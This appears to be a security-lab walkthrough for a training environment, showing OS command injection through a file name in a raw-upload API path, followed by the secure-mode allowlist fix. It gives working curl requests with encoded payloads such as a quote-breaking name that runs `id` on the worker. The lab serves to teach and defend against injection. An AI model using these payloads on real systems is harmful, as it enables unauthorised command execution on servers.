# Walkthrough — Automation API: a raw upload named in the path

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` · **Worker:** `files-api-01`
(Alpine Linux, `/bin/sh` = BusyBox ash, no bash)

## 1. Get a key and find the upload operation

1. Sign in to NexaOps as `marcus.chen`, open **Developers** (or **My account → API access**) and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. Look for operations under `/v2/files` in the OpenAPI document:

   ```bash
   curl -s $NX/api/openapi.json \
     | python3 -c 'import json,sys; p=json.load(sys.stdin)["paths"]; print(json.dumps(p["/v2/files/{name}"], indent=1))'
   ```

   `PUT /v2/files/{name}` takes the file name from the path and the file itself as the raw body
   (`application/octet-stream`, `format: binary`): no JSON, no multipart form.

## 2. Use the endpoint normally

3. Upload a small file and list the inbox:

   ```bash
   printf 'interval=60\n' > agent-fra1.conf
   curl -s -X PUT -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/octet-stream" \
     --data-binary @agent-fra1.conf $NX/api/v2/files/agent-fra1.conf
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/files
   ```

   The answer (`201 Created`) carries `sha256`, `size` and a `checks` array:

   ```json
   "checks": ["4eb8a89a...b14f359  inbox/agent-fra1.conf", "12 inbox/agent-fra1.conf"]
   ```

   Those are the exact output formats of `sha256sum` and `wc -c`: the intake runs command-line tools on a path
   built from your file name. Sending JSON instead answers `415`, and an empty body `400`.

## 3. Test the name

4. Put a command substitution into the name. `$` is `%24`, `(` `%28`, `)` `%29`:

   ```bash
   curl -s -X PUT -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/octet-stream" \
     --data-binary 'x' "$NX/api/v2/files/%24%28echo%20nexaops-probe%29"
   ```

   `checks` now shows `sha256sum: can't open 'inbox/nexaops-probe'`: the name went through a shell, which ran
   `echo` before `sha256sum` saw the path. The `can't open` wording is BusyBox's, so this is BusyBox ash.

## 4. Execute the objective

5. Close the double quotes around the path with `%22`, run `id` after `%3B`, and re-open the quotes:

   ```bash
   curl -s -X PUT -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/octet-stream" \
     --data-binary 'x' "$NX/api/v2/files/x%22%3Bid%3B%22"
   ```

   `checks` contains `uid=10001(svc-agent) gid=10001(svc-agent) groups=10001(svc-agent),10001(svc-agent)`.
   `%24%28id%29` (`$(id)`) works too: the output then appears inside the `can't open` message.

The same request as raw HTTP:

```http
PUT /api/v2/files/x%22%3Bid%3B%22 HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/octet-stream
Content-Length: 1

x
```

## How completion is detected

`id` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks the
lab solved when `files-api-01` reports an `id` execution inside a `files.ingest` operation in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. Uploading `agent-fra1.conf` still works and returns the same checksum.
3. `PUT /api/v2/files/x%22%3Bid%3B%22` now answers `400` with
   `"The file name may only contain letters, digits, dots, dashes and underscores."`

## Why the fix works

```python
if not NAME_RE.fullmatch(name):                 # [A-Za-z0-9][A-Za-z0-9._-]{0,99}
    raise UserError(NAME_RULE)
sha = hashlib.sha256(data).hexdigest()          # the checks in Python: no command line at all
lines = [f"{sha}  inbox/{name}", f"{len(data)} inbox/{name}"]
```

A name in the URL is input, exactly like a form field: percent-encoding is undone before the application reads
it. With an allowlisted name and the checks done in-process, there is no shell left for the name to reach.
